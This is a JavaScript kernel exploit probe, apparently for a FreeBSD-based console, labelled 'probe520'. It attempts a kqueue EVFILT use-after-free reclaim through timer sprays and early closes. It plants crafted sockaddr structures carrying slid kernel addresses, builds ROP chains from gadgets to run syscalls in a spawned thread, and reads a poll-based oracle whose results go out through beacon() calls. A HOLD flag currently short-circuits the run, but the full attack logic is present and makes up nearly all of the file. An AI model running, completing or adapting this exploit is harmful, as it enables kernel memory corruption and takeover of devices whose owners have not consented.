// probe520 — EVFILT -15 reclaim, dump-aware shape from the allocator audit.
// KD=450 past decoys (worker backlog), KF=24 far-future primer hooks,
// KV=24 past victims (queued), then close(kqF), close(kqV), 96 bind(120).
// Oracle: maxfilesperproc -> poll(0x401) EINVAL.
const SYS = { kqueue: 362, kevent: 363, close: 6, socket: 97, socketpair: 135, sendto: 133, recvfrom: 29, nanosleep: 240, poll: 209, bind: 104 };
const KD = 450, KF = 24, KV = 24, B = 96, SA_LEN = 120, BIG = 0x401;
const FILTER_FLAGS = 0x0011fff1;
const SLIDE = 0x529a0000n;
const THUNK = 0xffffffff80472868n + SLIDE;
const MAXF = 0xffffffff83b60428n + SLIDE;
let decCh = 0, fillCh = 0, vicCh = 0, evbuf = 0, sa = 0, pbig = 0;
let tsPast = 0, tsFuture = 0, tsZero = 0, sleepWake = 0, sleep200 = 0, sleep2 = 0, parkTs = 0;
let sp = 0, hbuf = 0, spRd = -1, spWr = -1;
let kqD = -1, kqF = -1, kqV = -1, kqO = -1, bsock = -1;
let basePoll = -2, baseEr = -1, helper = -2, hw = -2, oracle = -2;
let p1 = -2, p1e = -1, p2 = -2, p2e = -1;
let param = 0;
const HOLD = true; // EVFILT reclaim lane closed for this session
function fillEvents(base, count, ident0, tsAddr) {
  for (let i = 0; i < count; i++) {
    const b = base + i * 0x20;
    write64(b, BigInt(ident0 + i) & 0x7fffffffn);
    write32(b + 8, FILTER_FLAGS);
    write32(b + 0xc, 0);
    write64(b + 0x10, tsAddr);
    write64(b + 0x18, 0n);
  }
}
function buildBig() {
  for (let i = 0; i < BIG; i++) { write32(pbig + i * 8, 0xffffffff); write32(pbig + i * 8 + 4, 0); }
}
function buildSa() {
  for (let i = 0; i < SA_LEN; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, 2); write8(sa + 3, 80);
  write8(sa + 4, 192); write8(sa + 5, 0); write8(sa + 6, 2); write8(sa + 7, 1);
  write64(sa + 0x48, 0n);
  write16(sa + 0x50, 0x100);
  write64(sa + 0x58, THUNK);
  write64(sa + 0x60, MAXF);
}
function makeThread(t, stSize, body) {
  const st = malloc(stSize);
  const p = malloc(0x68);
  const tl = malloc(0x40), ct = malloc(8), pt = malloc(8);
  const hH = st + 0x400;
  const hb = [];
  hb.push(t.pop_rax); hb.push(t.ret);
  body(hb, hH);
  for (let i = 0; i < hb.length; i++) write64(hH + i * 8, hb[i]);
  write64(p + 0x00, t.pop_rax);
  write64(p + 0x10, st);
  write64(p + 0x18, 0x400);
  write64(p + 0x20, tl);
  write64(p + 0x30, ct);
  write64(p + 0x38, pt);
  return p;
}
function poc_prepare() {
  decCh = malloc(KD * 0x20);
  fillCh = malloc(KF * 0x20);
  vicCh = malloc(KV * 0x20);
  evbuf = malloc(KF * 0x20);
  sa = malloc(SA_LEN);
  pbig = malloc(BIG * 8);
  tsPast = malloc(16); tsFuture = malloc(16); tsZero = malloc(16);
  write64(tsZero, 0n); write64(tsZero + 8, 0n);
  sleepWake = malloc(16); sleep200 = malloc(16); sleep2 = malloc(16); parkTs = malloc(16);
  sp = malloc(8); hbuf = malloc(8); write8(hbuf, 0x42);
  write64(tsPast, 0xffffffffffffffffn); write64(tsPast + 8, 0n);
  write64(tsFuture, 99n); write64(tsFuture + 8, 0n);
  write64(sleepWake, 0n); write64(sleepWake + 8, 200000n);
  write64(sleep200, 0n); write64(sleep200 + 8, 200000000n);
  write64(sleep2, 2n); write64(sleep2 + 8, 0n);
  write64(parkTs, 100n); write64(parkTs + 8, 0n);
  globalThis.POC_ROUNDS = 1;
  globalThis.PROBE_OUTPUTS = [];
}
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const ER = { address: t.errno_fn, args: [], tag: 'errno' };
  if (HOLD) return [ER];
  if (R === 0) return [
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqD' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqF' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqV' },
    { rax: SYS.socket, address: t.syscall_wrapper, args: [2, 2, 0], tag: 'bsock' },
    { rax: SYS.socketpair, address: t.syscall_wrapper, args: [1, 1, 0, sp], tag: 'sp' },
    { rax: SYS.kqueue, address: t.syscall_wrapper, args: [], tag: 'kqO' },
    ER];
  if (R === 1) {
    buildBig(); buildSa();
    fillEvents(decCh, KD, 0x1000, tsPast);
    fillEvents(fillCh, KF, 0x5000, tsFuture);
    fillEvents(vicCh, KV, 0x7000, tsPast);
    const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
    const thrNew = lk + 0x1d470;
    if (!param) {
      param = makeThread(t, 0x6000, (hb, hH) => {
        const ev = (kq, list, n) => {
          hb.push(t.pop_rax); hb.push(SYS.kevent);
          hb.push(t.pop_rdi); hb.push(kq);
          hb.push(t.pop_rsi); hb.push(list);
          hb.push(t.pop_rdx); hb.push(n);
          hb.push(t.pop_rcx); hb.push(0);
          hb.push(t.pop_r8); hb.push(0);
          hb.push(t.pop_r9); hb.push(0);
          hb.push(t.syscall_wrapper);
        };
        ev(kqD, decCh, KD);
        ev(kqF, fillCh, KF);
        ev(kqV, vicCh, KV);
        hb.push(t.pop_rax); hb.push(SYS.nanosleep);
        hb.push(t.pop_rdi); hb.push(sleepWake);
        hb.push(t.pop_rsi); hb.push(0);
        hb.push(t.syscall_wrapper);
        for (const kq of [kqF, kqV]) {
          hb.push(t.pop_rax); hb.push(SYS.close);
          hb.push(t.pop_rdi); hb.push(kq);
          hb.push(t.syscall_wrapper);
        }
        // Forced-dump control: rearm kqO with 24 long timers instead of binds.
        ev(kqO, fillCh, KF);
        hb.push(t.pop_rax); hb.push(SYS.sendto);
        hb.push(t.pop_rdi); hb.push(spWr);
        hb.push(t.pop_rsi); hb.push(hbuf);
        hb.push(t.pop_rdx); hb.push(1);
        hb.push(t.pop_rcx); hb.push(0);
        hb.push(t.pop_r8); hb.push(0);
        hb.push(t.pop_r9); hb.push(0);
        hb.push(t.syscall_wrapper);
        const loop = hb.length;
        hb.push(t.pop_rax); hb.push(SYS.nanosleep);
        hb.push(t.pop_rdi); hb.push(parkTs);
        hb.push(t.pop_rsi); hb.push(0);
        hb.push(t.syscall_wrapper);
        hb.push(t.pop_rsp); hb.push(hH + loop * 8);
      });
    }
    return [
      { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, BIG, 0], tag: 'basePoll' },
      { address: thrNew, args: [param, 0x68], tag: 'helper' },
      { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep200, 0], tag: 'sleep200' },
      ER];
  }
  if (R === 2) return [
    { rax: SYS.recvfrom, address: t.syscall_wrapper, args: [spRd, hbuf, 1, 0x80, 0, 0], tag: 'hw' },
    { rax: SYS.kevent, address: t.syscall_wrapper, args: [kqO, 0, 0, evbuf, KF, tsZero], tag: 'oracle' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, BIG, 0], tag: 'post1' }, ER];
  return [
    { rax: SYS.nanosleep, address: t.syscall_wrapper, args: [sleep2, 0], tag: 'sleep2' },
    { rax: SYS.poll, address: t.syscall_wrapper, args: [pbig, BIG, 0], tag: 'post2' }, ER];
}
function poc_done() {
  const v = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  const num = (x) => (x === null || x === undefined ? -2 : Number(BigInt.asIntN(64, x)));
  const errnoAt = (p) => {
    try {
      const x = BigInt.asUintN(64, p);
      if (x < 0x800000000n || x >= 0x900000000n) return -1;
      return read_uint32(read_memory(Number(x), 4, 'e'), 0);
    } catch (e) { return -1; }
  };
  if (HOLD) { beacon('P520HOLD', 'EVFILT dump audit'); return true; }
  if (R === 0) {
    kqD = num(v[1]); kqF = num(v[2]); kqV = num(v[3]); bsock = num(v[4]); kqO = num(v[6]);
    try { spRd = read_uint32(read_memory(sp, 4, 's'), 0); spWr = read_uint32(read_memory(sp + 4, 4, 's'), 0); } catch (e) {}
    beacon('P520R', `kqD=${kqD}|kqF=${kqF}|kqV=${kqV}|kqO=${kqO}|sock=${bsock}|sp=${spRd},${spWr}|slide=0x${SLIDE.toString(16)}`);
    return false;
  }
  if (R === 1) {
    basePoll = num(v[1]); helper = num(v[2]); const ep = v[4]; if (ep !== null && ep !== undefined) baseEr = errnoAt(ep);
    beacon('P520B', `base=${basePoll}/${baseEr}|helper=${helper}|KD=${KD}|KF=${KF}|KV=${KV}|B=${B}|slide=0x${SLIDE.toString(16)}`);
    return false;
  }
  if (R === 2) {
    hw = num(v[1]); oracle = num(v[2]); p1 = num(v[3]); const ep = v[4]; if (ep !== null && ep !== undefined) p1e = errnoAt(ep);
    beacon('P520P1', `hw=${hw}|oracle=${oracle}|maxf=${p1}/${p1e}`);
    return false;
  }
  p2 = num(v[2]); const ep = v[3]; if (ep !== null && ep !== undefined) p2e = errnoAt(ep);
  beacon('P520', `base=${basePoll}/${baseEr}|post1=${p1}/${p1e}|post2=${p2}/${p2e}|slide=0x${SLIDE.toString(16)}`);
  return false;
}
function poc_finish() {}
